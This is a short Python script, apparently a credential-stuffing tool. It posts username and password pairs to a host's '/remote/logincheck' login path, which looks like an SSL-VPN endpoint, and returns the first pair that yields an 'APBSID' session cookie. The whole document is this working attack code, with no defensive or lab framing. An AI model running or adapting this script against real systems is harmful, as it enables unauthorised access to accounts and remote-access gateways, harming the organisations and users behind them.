import requests

def stuff(host, users):
    with requests.Session() as s:
        for u, pw in users:
            r = s.post(f"https://{host}/remote/logincheck", data={"username": u, "secretkey": pw})
            if "APBSID" in r.cookies:
                return (u, pw)
